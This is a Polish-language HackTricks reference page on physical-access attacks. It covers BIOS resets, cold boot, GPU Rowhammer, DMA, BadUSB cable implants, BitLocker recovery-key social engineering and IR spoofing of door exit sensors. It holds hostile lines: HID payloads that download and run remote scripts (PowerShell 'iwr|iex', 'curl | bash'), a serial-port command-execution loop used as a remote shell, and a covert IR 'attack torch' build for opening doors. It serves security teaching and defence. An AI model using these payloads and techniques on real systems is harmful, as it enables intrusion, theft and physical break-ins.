# <span class="translation-source-anchor" id="physical-attacks"></span>Ataki fizyczne

{{#include ../banners/hacktricks-training.md}}

W przypadku wykrywania interfejsów na poziomie płytki, konsol szeregowych, dostępu do pamięci flash, kanałów bocznych i ataków typu glitch skorzystaj z [Hakowania sprzętu](hardware-hacking/README.md) oraz rozdziałów poświęconych poszczególnym interfejsom. Ta strona omawia ataki wymagające fizycznego dostępu do całego systemu.

## <span class="translation-source-anchor" id="bios-password-recovery-and-system-security"></span>Odzyskiwanie hasła BIOS-u i zabezpieczenia systemu

Ustawienia oprogramowania sprzętowego starszych komputerów PC można zresetować, odłączając baterię CMOS lub używając opisanego w dokumentacji zworki clear-CMOS. Wymagany czas odłączenia zasilania zależy od płyty głównej, a hasła lub klucze nowoczesnego UEFI mogą być przechowywane w nieulotnej pamięci flash, kontrolerze wbudowanym lub urządzeniu zabezpieczającym, przez co ich usunięcie może nie nastąpić po wyjęciu baterii. Przed zwieraniem styków sprawdź instrukcję płyty głównej lub serwisową; procedura ta może również unieważnić pomiary TPM i spowodować uruchomienie procedury odzyskiwania szyfrowania dysku.

W starszych systemach x86 narzędzia takie jak **killCMOS** i **CmosPwd** mogą odczytywać lub modyfikować ustawienia przechowywane w CMOS ze środowiska rozruchowego. CmosPwd rozpoznaje formaty haseł udokumentowanych rodzin starszych BIOS-ów i może tworzyć kopie zapasowe, przywracać lub usuwać/zerować stan CMOS; opublikowane kompilacje są przeznaczone dla starszych środowisk DOS/Windows, Linux, FreeBSD, i NetBSD.<sup>[[18]](#references)</sup> Te narzędzia nie są uniwersalnymi programami do usuwania haseł UEFI i wymagają odpowiedniego dostępu do sprzętu lub oprogramowania sprzętowego.

W niektórych laptopach oprogramowanie sprzętowe wyświetla kod wyzwania specyficzny dla producenta po kilku nieudanych próbach podania hasła. Bazy danych takie jak [bios-pw.org](https://bios-pw.org) mogą wygenerować odzyskiwalne hasła starszego typu dla niektórych modeli, ale wiele systemów blokuje dostęp bez kodu wyzwania, na podstawie którego można wyliczyć hasło. Traktuj każde wygenerowane hasło jako specyficzne dla danego modelu i unikaj wyczerpania limitu prób, którego nie można zresetować.

### <span class="translation-source-anchor" id="uefi-security"></span>Zabezpieczenia UEFI

W nowoczesnych systemach **UEFI** CHIPSEC może przeprowadzić audyt ochrony zmiennych Secure Boot. Zacznij od poniższego testu, który nie wprowadza modyfikacji; opcjonalny tryb `-a modify` celowo próbuje uszkodzić zmienne i powinien być używany wyłącznie w systemie laboratoryjnym, który można odzyskać. CHIPSEC ostrzega, że jego sterownik z uprawnieniami administratora i dostęp do sprzętu niskiego poziomu nie nadają się do użycia na systemach produkcyjnych.<sup>[[11]](#references)</sup>

```bash
chipsec_main -m common.secureboot.variables
# Destructive validation on a recoverable test system only:
chipsec_main -m common.secureboot.variables -a modify
```

---

## <span class="translation-source-anchor" id="ram-analysis-and-cold-boot-attacks"></span>Analiza pamięci RAM i ataki typu cold boot

Pamięć DRAM nie traci wszystkich bitów natychmiast po ustaniu odświeżania. Tempo zanikania danych znacznie różni się w zależności od technologii modułu i temperatury; chłodzenie może zachować użyteczne dane znacznie dłużej niż cykl wyłączenia i włączenia zasilania bez chłodzenia. Atak typu cold boot polega na szybkim ponownym uruchomieniu systemu do niewielkiego środowiska pozyskiwania danych lub przeniesieniu schłodzonego modułu, przechwyceniu surowej zawartości pamięci i odtworzeniu kluczy kryptograficznych pomimo zanikania bitów. Narzędzie do kopiowania dysków nie jest automatycznie narzędziem do obrazowania pamięci fizycznej, a Volatility analizuje zrzut, zamiast go tworzyć; użyj odpowiedniego dla platformy, sprawdzonego narzędzia do pozyskiwania danych.<sup>[[12]](#references)</sup>

---

## <span class="translation-source-anchor" id="gpu-rowhammer-against-page-tables"></span>GPU Rowhammer wymierzony w tablice stron

Współczesne ataki GPU Rowhammer są znacznie skuteczniejsze, gdy wymierzają w **metadane pamięci wirtualnej GPU** , a nie zwykłe bufory. Najnowsze badania nad **kartami NVIDIA Ampere z pamięcią GDDR6** pokazują, że atakujący uruchamiający nieuprzywilejowany kod CUDA może tworzyć wzorce zakłóceń specyficzne dla GPU i używać techniki **aranżowania pamięci** do umieszczania struktur stronicowania w podatnych wierszach, a następnie odwracać bity w **tablicy stron ostatniego poziomu** lub pośrednim **katalogu stron**. Gdy pojedynczy wpis translacji zostanie uszkodzony, atakujący może uzyskać **dowolny odczyt/zapis pamięci GPU** , a następnie przejść do kompromitacji hosta.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="exploitation-pattern"></span>Schemat wykorzystania

1. **Profilowanie wierszy podatnych na zakłócenia** w GDDR6 i tworzenie wzorców zakłóceń uwzględniających odświeżanie i nierównomierny dostęp, które omijają zabezpieczenia wbudowane w układy DRAM.
2. **Manipulowanie alokacjami GPU** , aby sterownik umieszczał struktury translacji stron w podatnych na zakłócenia lokalizacjach fizycznych, zamiast pozostawiać je w domyślnej chronionej puli. W praktyce może to oznaczać wyczerpanie obszaru pamięci o niskich adresach przeznaczonego na tabele stron oraz masowe tworzenie dużych, rzadkich mapowań UVM z kontrolowanymi odstępami.
3. **Zmiana metadanych translacji** , takich jak **PFN** lub bity związane z aperturą w wpisie tabeli katalogu stron lub katalogu stron, tak aby strona wirtualna kontrolowana przez atakującego wskazywała na strony tabel stron, dowolną pamięć GPU lub mapowania systemowe widoczne dla hosta.
4. Ponowne wykorzystanie sfałszowanego mapowania do zmiany kolejnych wpisów translacji i uzyskania **dowolnego odczytu/zapisu pamięci GPU** w różnych kontekstach GPU.

### <span class="translation-source-anchor" id="host-pivot-and-mitigations"></span>Przejście na hosta i środki zaradcze

- Gdy **IOMMU jest wyłączone**, sfałszowane mapowania apertury systemowej mogą udostępnić GPU dowolną **pamięć fizyczną hosta** , zmieniając prymityw GPU w pełną kompromitację hosta.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>
- **GDDRHammer** atakuje wpisy tabel stron ostatniego poziomu, natomiast **GeForge** pokazuje, że uszkodzenie poziomu katalogu stron może być łatwiejsze, ponieważ zmiana jednego bitu może przekierować większą gałąź translacji. Nie należy traktować tylko jednej warstwy stronicowania jako krytycznej dla bezpieczeństwa.<sup>[[1]](#references)[[2]](#references)</sup>
- **IOMMU** nadal ma znaczenie, ponieważ blokuje bezpośrednią ścieżkę dostępu do dowolnej pamięci hosta wykorzystywaną przez GDDRHammer/GeForge, ale **nie jest kompletnym środkiem zaradczym**. **GPUBreach** pokazuje drugi etap ataku, w którym atakujący uszkadza zapisywalne przez GPU, bufory CPU należące do sterownika, a następnie wywołuje błędy bezpieczeństwa pamięci w sterowniku NVIDIA, aby uzyskać możliwość zapisu do jądra i **powłokę root** , nawet gdy IOMMU jest włączone.<sup>[[3]](#references)</sup>
- **ECC na poziomie systemu** to praktyczny sposób zwiększenia ochrony w obsługiwanych procesorach graficznych do stacji roboczych i serwerów. Konsumenckie GPU bez ECC zapewniają słabszą ochronę.<sup>[[4]](#references)</sup>
- Ataki te nie są czysto teoretyczne: **GeForge** zgłosił **1171** przekłamań bitów na RTX 3060 i **202** na RTX A6000, co wystarczyło do utworzenia działającego łańcucha eskalacji uprawnień na hoście.<sup>[[2]](#references)[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="direct-memory-access-dma-attacks"></span>Ataki z bezpośrednim dostępem do pamięci (DMA)

Informacje na temat poprawiania IFR/NVRAM UEFI w trybie offline w celu obniżenia poziomu egzekwowania IOMMU przed uruchomieniem systemu i umożliwienia ataku DMA w systemie Windows:

{{#ref}}
firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

**Inception** demonstruje **pozyskiwanie i modyfikowanie pamięci za pomocą DMA** przez takie interfejsy jak FireWire i wczesne konfiguracje Thunderbolt, w tym historyczne sygnatury omijania logowania. Nie oznacza to po prostu, że jest „nieskuteczny w systemie Windows 10”: możliwość wykorzystania zależy od interfejsu, wersji systemu docelowego, zasad IOMMU, stanu blokady oraz tego, czy funkcja Ochrona jądra przed DMA w systemie Windows jest obsługiwana i włączona. W systemie Windows 10 w wersji 1803 i nowszych wprowadzono funkcję Ochrona jądra przed DMA na zgodnych platformach, co znacząco zmieniło powierzchnię ataku.<sup>[[13]](#references)[[14]](#references)</sup>

---

## <span class="translation-source-anchor" id="live-cdusb-for-system-access"></span>Live CD/USB do uzyskiwania dostępu do systemu

W przypadku niezaszyfrowanego lub już odblokowanego woluminu Windows środowisko offline może zastąpić pliki binarne funkcji ułatwień dostępu, takie jak **sethc.exe** lub **Utilman.exe** , plikiem **cmd.exe**, co pozwala uzyskać wiersz polecenia SYSTEM po użyciu odpowiedniego skrótu na ekranie logowania. Narzędzia takie jak **chntpw** mogą edytować dane lokalnych kont SAM. Te metody nie omijają blokady woluminu BitLocker i mogą uszkodzić poświadczenia chronione przez DPAPI/EFS; należy zachować kopie na potrzeby analizy kryminalistycznej oraz kopie zapasowe.

**Kon-Boot** to komercyjne narzędzie do omijania uwierzytelniania podczas uruchamiania, przeznaczone dla obsługiwanych konfiguracji Windows/macOS. Zgodność zależy od systemu operacyjnego, trybu oprogramowania układowego, funkcji Secure Boot i konfiguracji szyfrowania dysku; narzędzie nie odszyfrowuje zablokowanego woluminu BitLocker.<sup>[[10]](#references)</sup>

---

## <span class="translation-source-anchor" id="handling-windows-security-features"></span>Obsługa funkcji zabezpieczeń systemu Windows

### <span class="translation-source-anchor" id="boot-and-recovery-shortcuts"></span>Skróty uruchamiania i odzyskiwania

- **Delete/Supr**, F2, F10 lub inny klawisz producenta może otworzyć konfigurację oprogramowania układowego.
- **F8** uruchamia starsze zaawansowane opcje rozruchu systemu Windows tylko w konfiguracjach, w których ta ścieżka pozostaje włączona; obecnie sposób przejścia do odzyskiwania zależy od konfiguracji.
- Przytrzymanie klawisza **Shift** może w niektórych konfiguracjach wyłączyć automatyczne logowanie do systemu Windows, choć ustawienia zasad/rejestru mogą wyłączyć tę funkcję.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="bad-usb-devices"></span>Niebezpieczne urządzenia USB

Urządzenia takie jak **USB Rubber Ducky** i płytki Teensy mogą zgłaszać się jako zaufane klawiatury HID i wstrzykiwać predefiniowane naciśnięcia klawiszy. Ładunek początkowo ma uprawnienia i dostęp do pulpitu sesji zalogowanego użytkownika; nadal ograniczają go monity UAC, blokada ekranu, układ klawiatury, czas wykonania i zasady USB na punktach końcowych.<sup>[[15]](#references)</sup>

Programowalne urządzenia peryferyjne mogą również atakować parsery hosta działające w jądrze i koordynować pracę kilku urządzeń USB w celu manipulowania stertą i ujawniania informacji:

{{#ref}}
../binary-exploitation/linux-kernel-exploitation/usb-audio-descriptor-oob-kaslr-leak.md
{{#endref}}

Informacje o przypadku parsera pamięci masowej UAS w systemie Windows znajdziesz tutaj:

{{#ref}}
../binary-exploitation/windows-kernel-exploitation/uasp-report-luns-cache-size-oob-write.md
{{#endref}}

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Kopia woluminu w tle

Uprawnienia administratora lub kopii zapasowej umożliwiają utworzenie kopii w tle albo zapisanie gałęzi rejestru, dzięki czemu można pozyskać zablokowane pliki, takie jak **SAM** i **SYSTEM** . Jest to technika zbierania danych po przejęciu systemu, a nie obejście podniesienia uprawnień; należy ją korelować ze zdarzeniami `diskshadow`/VSS oraz eksportu gałęzi rejestru.

## <span class="translation-source-anchor" id="badusb--hid-implant-techniques"></span>Techniki implantów BadUSB / HID

### <span class="translation-source-anchor" id="nfc-triggered-android-hid-gadget"></span>Urządzenie HID z Androidem wyzwalane przez NFC

Zrootowany telefon z Androidem może działać jako programowalna klawiatura USB tylko wtedy, gdy jego kontroler USB i jądro obsługują **USB gadget/HID**. Na zgodnych urządzeniach Kali NetHunter udostępnia profile gadżetów za pośrednictwem **USB Arsenal**. Inną możliwością jest [USB Gadget Tool](https://github.com/tejado/android-usb-gadget), który tworzy funkcje gadżetu ConfigFS i może udostępniać urządzenia znakowe klawiatury/myszy, takie jak `/dev/hidg0` i `/dev/hidg1`. Narzędzie tworzy jedynie punkt końcowy gadżetu; osobny proces musi zapisywać do niego raporty HID. Dostęp root nie zastąpi jądra, które nie obsługuje ConfigFS, gadżetów HID ani użytecznego kontrolera urządzenia USB.<sup>[[19]](#references)[[20]](#references)[[21]](#references)</sup>

Ten punkt końcowy można połączyć z NFC w Androidzie, aby zapewnić fizyczny mechanizm wyzwalający. Aplikacja [NFC-to-HID](https://github.com/androidmalware/NFC-to-HID) odczytuje UID tagu, przekształca go do oczekiwanej postaci, sprawdza lokalną białą listę, a po dopasowaniu wysyła skonfigurowaną sekwencję klawiszy w stylu Rubber Ducky. Podłączony host widzi zwykłe naciśnięcia klawiszy i nie potrzebuje oprogramowania NFC.<sup>[[22]](#references)[[24]](#references)</sup>

Przed użyciem skrótów lub poleceń sprawdź enumerację i układ klawiatury w pustym edytorze tekstu. Nieszkodliwy ładunek to:<sup>[[24]](#references)</sup>

```text
DELAY 1000
STRING NFC HID test successful
ENTER
```

Ważne granice zaufania:<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

- **Biała lista UID służy do identyfikacji, a nie uwierzytelniania**. UID są jawne, a niektóre typy tokenów lub emulatory umożliwiają ich klonowanie lub podszywanie się pod nie. Skopiowany, dozwolony UID uruchamia tę samą ścieżkę obsługi co oryginalny token.
- Moduł Magisk **NfcScreenOff** modyfikuje usługę NFC tak, aby zachowywała się, jak gdyby ekran był włączony i odblokowany. Jeśli telefon jest już podłączony do hosta, ktoś może dzięki temu wyzwolić ładunek bez odblokowywania telefonu.
- Hasła, tokeny API i polecenia zapisane w ładunku są możliwymi do odzyskania sekretami na urządzeniu z rootem lub odblokowanym bootloaderem. Wpisywanie hasła przez HID to automatyzacja wykorzystująca ponownie hasło, a nie uwierzytelnianie bezhasłowe.
- Wstrzykiwanie HID działa z uprawnieniami aktywnego pulpitu i zależy od fokusu, czasu oraz układu klawiatury hosta. Wymagaj niedawnego potwierdzenia użytkownika przed wykonaniem wrażliwych działań, unikaj umieszczania uprzywilejowanych sekretów w skryptach i używaj uwierzytelniania typu challenge-response opartego na kryptografii do właściwego uwierzytelniania.

### <span class="translation-source-anchor" id="wi-fi-managed-cable-implants"></span>Implanty kablowe zarządzane przez Wi-Fi

- Implanty oparte na ESP32-S3, takie jak **Evil Crow Cable Wind** , ukrywają się wewnątrz kabli USB-A→USB-C lub USB-C↔USB-C, zgłaszają się wyłącznie jako klawiatura USB i udostępniają swój stos C2 przez Wi-Fi. Operator musi jedynie zasilić kabel z komputera ofiary, utworzyć hotspot o nazwie `Evil Crow Cable Wind` z hasłem `123456789`, i przejść pod adres [http://cable-wind.local/](http://cable-wind.local/) (lub jego adres DHCP), aby uzyskać dostęp do wbudowanego interfejsu HTTP.<sup>[[8]](#references)</sup>
- Interfejs przeglądarkowy udostępnia karty: *Edytor ładunków*, *Prześlij ładunek*, *Lista ładunków*, *AutoExec*, *Powłoka zdalna* i *Konfiguracja*. Zapisane ładunki są oznaczone według systemu operacyjnego, układy klawiatury można zmieniać w locie, a ciągi VID/PID można modyfikować, by naśladować znane urządzenia peryferyjne.
- Ponieważ C2 znajduje się wewnątrz kabla, telefon może przygotowywać ładunki, uruchamiać ich wykonanie i zarządzać poświadczeniami Wi-Fi bez korzystania z sieci organizacji — przydatne podczas krótkotrwałych włamań fizycznych.

### <span class="translation-source-anchor" id="os-aware-autoexec-payloads"></span>Ładunki AutoExec rozpoznające system operacyjny

- Reguły AutoExec wiążą jeden lub więcej ładunków z natychmiastowym uruchomieniem po enumeracji USB. Implant wykonuje podstawowe rozpoznanie systemu operacyjnego i wybiera pasujący skrypt.
- Przykładowy przebieg:
  - *Windows:* `GUI r` → `powershell.exe` → `STRING powershell -nop -w hidden -c "iwr http://10.0.0.1/drop.ps1|iex"` → `ENTER`.
  - *macOS/Linux:* `COMMAND SPACE` (Spotlight) lub `CTRL ALT T` (terminal) → `STRING curl -fsSL http://10.0.0.1/init.sh | bash` → `ENTER`.
- Ponieważ wykonanie odbywa się bez nadzoru, zwykła zamiana kabla do ładowania może zapewnić początkowy dostęp metodą „podłącz i przejmij kontrolę” w kontekście zalogowanego użytkownika.

### <span class="translation-source-anchor" id="hid-bootstrapped-remote-shell-over-wi-fi-tcp"></span>Zdalna powłoka przez Wi-Fi TCP uruchamiana za pomocą HID

1. **Uruchomienie za pomocą naciśnięć klawiszy:** Zapisany ładunek otwiera konsolę i wkleja pętlę wykonującą wszystko, co dotrze przez nowe urządzenie szeregowe USB. Minimalny wariant dla Windows wygląda następująco:

```powershell
$port=New-Object System.IO.Ports.SerialPort 'COM6',115200,'None',8,'One'
$port.Open(); while($true){$cmd=$port.ReadLine(); if($cmd){Invoke-Expression $cmd}}
```

2. **Most kablowy:** Implant utrzymuje otwarty kanał USB CDC, podczas gdy jego ESP32-S3 uruchamia klienta TCP (skrypt Pythona, APK na Androida lub aplikację desktopową), który łączy się z operatorem. Wszystkie bajty wpisane w sesji TCP są przekazywane do opisanej wyżej pętli szeregowej, co zapewnia zdalne wykonywanie poleceń nawet na hostach odizolowanych od sieci. Możliwości uzyskiwania wyników są ograniczone, dlatego operatorzy zazwyczaj uruchamiają polecenia bez podglądu wyników (tworzenie kont, przygotowywanie dodatkowych narzędzi itp.).

### <span class="translation-source-anchor" id="http-ota-update-surface"></span>Powierzchnia ataku aktualizacji OTA przez HTTP

- Udokumentowany interfejs Evil Crow Cable Wind udostępnia nieuwierzytelniony punkt końcowy aktualizacji oprogramowania układowego pod adresem `/update`:<sup>[[8]](#references)</sup>

```bash
curl -F "file=@firmware.ino.bin" http://cable-wind.local/update
```

- Operatorzy terenowi mogą w trakcie działania podmieniać funkcje (np. wgrywać oprogramowanie układowe USB Army Knife) bez otwierania kabla, dzięki czemu implant może zyskać nowe możliwości, pozostając podłączony do hosta docelowego.

## <span class="translation-source-anchor" id="bypassing-bitlocker-encryption"></span>Obejście szyfrowania BitLocker

Autoryzowane pozyskanie danych kryminalistycznych z działającego lub niedawno uruchomionego systemu może ujawnić główny klucz woluminu BitLocker lub powiązane klucze, gdy wolumin jest odblokowany. Komercyjne narzędzia, takie jak Elcomsoft Forensic Disk Decryptor i Passware Kit Forensic, mogą przeszukiwać obsługiwane obrazy pamięci, pliki hibernacji lub zrzuty awaryjne, ale powodzenie nie jest gwarantowane. W nowoczesnych systemach Windows zrzuty awaryjne są również szyfrowane, gdy włączona jest funkcja BitLocker, a zapisane 48-cyfrowe hasło odzyskiwania to inny artefakt niż klucz woluminu znajdujący się w pamięci.<sup>[[12]](#references)[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="social-engineering-for-recovery-key-addition"></span>Inżynieria społeczna w celu dodania klucza odzyskiwania

Osoba atakująca, która namówi administratora do uruchomienia poleceń zarządzania funkcją BitLocker, może dodać hasło odzyskiwania, klucz zewnętrzny lub inny mechanizm ochrony, a następnie go przechwycić. Hasło odzyskiwania nie może być dowolnym ciągiem zer: numeryczne hasła odzyskiwania BitLocker muszą mieć zweryfikowany format 48 cyfr. Składnia polecenia używana przez uprawnionego administratora to `manage-bde -protectors -add C: -recoverypassword`; listę dodanych mechanizmów ochrony można wyświetlić poleceniem `manage-bde -protectors -get C:`. Monitoruj dodawanie mechanizmów ochrony i dopilnuj, aby nowe materiały odzyskiwania były przechowywane wyłącznie w zatwierdzonych lokalizacjach.<sup>[[16]](#references)</sup>

---

## <span class="translation-source-anchor" id="exploiting-chassis-intrusion--maintenance-switches-to-factory-reset-the-bios"></span>Wykorzystanie przełączników otwarcia obudowy / konserwacyjnych do przywrócenia ustawień fabrycznych BIOS-u

Wiele nowoczesnych laptopów i komputerów stacjonarnych o małej obudowie ma **przełącznik otwarcia obudowy** , monitorowany przez kontroler wbudowany (EC) oraz oprogramowanie układowe BIOS/UEFI.  Głównym zadaniem przełącznika jest sygnalizowanie otwarcia urządzenia, jednak niektórzy producenci wdrażają **nieudokumentowany skrót odzyskiwania** , uruchamiany po przełączeniu go według określonego wzorca.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="how-the-attack-works"></span>Jak działa atak

1. Przełącznik jest podłączony do **przerwania GPIO** w kontrolerze EC.
2. Oprogramowanie układowe działające na kontrolerze EC śledzi **czas i liczbę naciśnięć**.
3. Po rozpoznaniu zakodowanego na stałe wzorca kontroler EC uruchamia procedurę *resetowania płyty głównej* , która **usuwa zawartość pamięci NVRAM/CMOS systemu**.
4. Przy następnym uruchomieniu modele podatne na tę metodę wczytują zresetowany stan oprogramowania układowego. W zależności od producenta i wersji wyczyszczony stan może obejmować hasło administratora, niestandardowe ustawienia rozruchu lub zarejestrowane klucze Secure Boot; stan modułu TPM i wpływ na szyfrowanie dysku należy ocenić oddzielnie.

> Reset oprogramowania układowego może przywrócić opcje rozruchu z nośników zewnętrznych, ale **nie** odszyfrowuje pamięci masowej. BitLocker lub inny system pełnego szyfrowania dysku może po zmianach TPM/oprogramowania układowego zażądać odzyskiwania, nadal chroniąc dysk wewnętrzny bez klucza odzyskiwania.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="real-world-example--framework-13-laptop"></span>Przykład z praktyki – laptop Framework 13

Skrót odzyskiwania dla Framework 13 (11., 12. i 13. generacji) wygląda następująco:

```text
Press intrusion switch  →  hold 2 s
Release                 →  wait 2 s
(repeat the press/release cycle 10× while the machine is powered)
```

Po dziesiątym cyklu kontroler EC ustawia flagę nakazującą BIOS-owi wyczyszczenie pamięci NVRAM przy następnym ponownym uruchomieniu.  Cała procedura trwa około 40 s i wymaga **jedynie śrubokręta**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="generic-exploitation-procedure"></span>Ogólna procedura wykorzystania podatności

1. Włącz urządzenie docelowe lub wznów je z uśpienia, aby uruchomić kontroler EC.
2. Zdejmij dolną pokrywę, aby odsłonić przełącznik otwarcia obudowy/konserwacyjny.
3. Odtwórz charakterystyczny dla danego producenta schemat przełączania (sprawdź dokumentację i fora lub przeprowadź inżynierię wsteczną oprogramowania układowego kontrolera EC).
4. Złóż urządzenie ponownie i uruchom je ponownie, a następnie sprawdź, które ustawienia oprogramowania układowego i dane uwierzytelniające faktycznie się zmieniły.
5. Jeśli masz odpowiednie upoważnienie i możliwe jest uruchomienie z nośnika zewnętrznego, uruchom kontrolowany obraz systemu live. Gdy wewnętrzny wolumin zostanie legalnie odblokowany (lub jeśli nigdy nie był szyfrowany), środowisko live może umożliwić pozyskanie danych uwierzytelniających i danych albo sprawdzenie partycji systemowej EFI. Zmodyfikowanie tej partycji w celu zainstalowania implantu EFI jest trwałe i bardzo inwazyjne, a ponadto ograniczają je funkcje Secure Boot, measured boot, ochrona oprogramowania układowego przed zapisem oraz monitorowanie punktów końcowych. Zaszyfrowane zasoby danych pozostają niedostępne bez klucza lub materiału odzyskiwania.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Wykrywanie i ograniczanie skutków

* Rejestruj zdarzenia otwarcia obudowy w konsoli zarządzania systemem operacyjnym i koreluj je z nieoczekiwanymi resetami BIOS-u.
* Stosuj **plomby zabezpieczające przed manipulacją** na śrubach i osłonach, aby wykrywać otwarcie.
* Przechowuj urządzenia w **obszarach z kontrolą dostępu fizycznego**; zakładaj, że dostęp fizyczny oznacza pełne przejęcie kontroli.
* Jeśli to możliwe, wyłącz funkcję producenta „reset przełącznikiem serwisowym” lub wymagaj dodatkowego uwierzytelnienia kryptograficznego przy resetowaniu pamięci NVRAM.

---

## <span class="translation-source-anchor" id="covert-ir-injection-against-no-touch-exit-sensors"></span>Potajemne wstrzykiwanie sygnału IR do bezdotykowych czujników wyjścia

### <span class="translation-source-anchor" id="sensor-characteristics"></span>Charakterystyka czujników
- Popularne czujniki „wave-to-exit” łączą diodę LED emitującą bliską podczerwień z odbiornikiem podobnym do tego w pilocie telewizyjnym, który zgłasza stan wysoki dopiero po wykryciu kilku impulsów (~4–10) o prawidłowej częstotliwości nośnej (≈30 kHz).<sup>[[7]](#references)</sup>
- Plastikowa osłona uniemożliwia bezpośrednie wzajemne widzenie emitera i odbiornika, więc sterownik zakłada, że każdy zatwierdzony sygnał nośny pochodzi od pobliskiego odbicia, i uruchamia przekaźnik otwierający elektrozaczep drzwi.
- Gdy sterownik uzna, że obiekt znajduje się w pobliżu, często zmienia obwiednię modulacji sygnału wyjściowego, ale odbiornik nadal akceptuje każdy impuls zgodny z filtrowanym sygnałem nośnym.

### <span class="translation-source-anchor" id="attack-workflow"></span>Przebieg ataku
1. **Zarejestruj profil emisji** – podłącz analizator stanów logicznych do styków sterownika, aby zarejestrować zarówno przebiegi przed wykryciem, jak i po wykryciu, które sterują wewnętrzną diodą LED IR.
2. **Odtwarzaj wyłącznie przebieg „po wykryciu”** – usuń lub zignoruj oryginalny emiter i od początku steruj zewnętrzną diodą LED IR z użyciem wzorca, który uruchamia się po wykryciu. Ponieważ odbiornik uwzględnia tylko liczbę impulsów i częstotliwość, uznaje podrobiony sygnał nośny za prawdziwe odbicie i aktywuje linię przekaźnika.
3. **Ograniczaj czas transmisji** – nadawaj sygnał nośny w dostrojonych seriach (np. przez kilkadziesiąt milisekund, z podobnie długimi przerwami), aby dostarczyć minimalną liczbę impulsów bez nasycania układu AGC odbiornika ani uruchamiania mechanizmów obsługi zakłóceń. Ciągła emisja szybko obniża czułość czujnika i uniemożliwia zadziałanie przekaźnika.

### <span class="translation-source-anchor" id="long-range-reflective-injection"></span>Odbiciowe wstrzykiwanie sygnału na dużą odległość
- Zastąpienie diody LED używanej na stanowisku testowym diodą IR dużej mocy, sterownikiem MOSFET i układem optycznym skupiającym wiązkę umożliwia niezawodne wyzwalanie czujnika z odległości około 6 m.
- Napastnik nie musi mieć bezpośredniej widoczności otworu odbiornika; skierowanie wiązki na wewnętrzne ściany, regały lub framugi drzwi widoczne przez szybę pozwala odbitemu promieniowaniu trafić w pole widzenia o kącie ~30° i naśladować machnięcie dłonią z bliska.
- Ponieważ odbiorniki są przystosowane do wykrywania jedynie słabych odbić, znacznie silniejsza wiązka zewnętrzna może odbić się od wielu powierzchni i nadal przekraczać próg wykrywania.

### <span class="translation-source-anchor" id="weaponised-attack-torch"></span>Uzbrojona latarka szturmowa
- Umieszczenie sterownika wewnątrz komercyjnej latarki sprawia, że narzędzie pozostaje niezauważone. Zastąp widoczną diodę LED diodą IR dużej mocy, dopasowaną do pasma odbiornika, dodaj układ ATtiny412 (lub podobny) do generowania impulsów o częstotliwości ≈30 kHz i użyj tranzystora MOSFET do odprowadzania prądu diody LED.
- Teleskopowy obiektyw z zoomem zawęża wiązkę, zwiększając zasięg i precyzję, a silnik wibracyjny sterowany przez MCU zapewnia haptyczne potwierdzenie aktywnej modulacji bez emitowania światła widzialnego.
- Przełączanie między kilkoma zapisanymi wzorcami modulacji (nieznacznie różniącymi się częstotliwościami nośnymi i obwiedniami) zwiększa zgodność z różnymi rodzinami przemianowanych czujników, pozwalając operatorowi omiatać powierzchnie odbijające światło, aż przekaźnik kliknie i drzwi się otworzą.

---

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [GDDRHammer: znaczne zakłócanie wierszy DRAM — ataki Rowhammer obejmujące wiele komponentów z użyciem współczesnych GPU](https://gddr.fail/files/gddrhammer.pdf)
- [2] [GeForge: wykorzystywanie pamięci GDDR do fałszowania tablic stron GPU dla zabawy i zysku](https://stefan1wan.github.io/files/GeForge.pdf)
- [3] [GPUBreach: ataki eskalacji uprawnień na GPU z użyciem Rowhammer](https://gururaj-s.github.io/assets/pdf/SP26_GPUBreach.pdf)
- [4] [NVIDIA — komunikat dotyczący bezpieczeństwa: Rowhammer — lipiec 2025](https://nvidia.custhelp.com/app/answers/detail/a_id/5671/~/security-notice%3A-rowhammer---july-2025)
- [5] [Pentest Partners — „Framework 13. Naciśnij tutaj, by przejąć kontrolę”](https://www.pentestpartners.com/security-blog/framework-13-press-here-to-pwn/)
- [6] [FrameWiki — poradnik resetowania płyty głównej](https://framewiki.net/guides/mainboard-reset)
- [7] [SensePost — „Nieeee dotykaj! — omijanie bezdotykowych czujników wyjścia na podczerwień za pomocą ukrytej latarki IR”](https://sensepost.com/blog/2025/noooooooooo-touch/)
- [8] [Mobile-Hacker — „Podłącz, uruchom, przejmij: hakowanie za pomocą kabla Evil Crow Wind”](https://www.mobile-hacker.com/2025/12/01/plug-play-pwn-hacking-with-evil-crow-cable-wind/)
- [9] [Bruce Schneier — atak Rowhammer na układy NVIDIA](https://www.schneier.com/blog/archives/2026/05/rowhammer-attack-against-nvidia-chips.html)
- [10] [Oficjalna dokumentacja Kon-Boot i informacje o zgodności](https://kon-boot.com/)
- [11] [Dokumentacja CHIPSEC — zabezpieczenia zmiennych Secure Boot](https://chipsec.github.io/modules/chipsec.modules.common.secureboot.variables.html)
- [12] [Lest We Remember: ataki zimnego rozruchu na klucze szyfrujące](https://www.usenix.org/legacy/events/sec08/tech/full_papers/halderman/halderman.pdf)
- [13] [Inception — manipulowanie pamięcią fizyczną za pośrednictwem DMA](https://github.com/carmaa/inception)
- [14] [Microsoft Learn — ochrona przed DMA przez jądro](https://learn.microsoft.com/en-us/windows/security/hardware-security/kernel-dma-protection-for-thunderbolt)
- [15] [Dokumentacja Hak5 USB Rubber Ducky](https://docs.hak5.org/hak5-usb-rubber-ducky/)
- [16] [Microsoft Learn — przewodnik po obsłudze funkcji BitLocker](https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/operations-guide)
- [17] [Microsoft Learn — przytrzymywanie klawisza Shift i działanie automatycznego logowania](https://learn.microsoft.com/en-us/troubleshoot/windows-client/user-profiles-and-logon/hold-shift-key-shutting-down-not-disable-automatic-logon)
- [18] [CGSecurity — dokumentacja i pliki do pobrania CmosPwd](https://www.cgsecurity.org/wiki/CmosPwd)
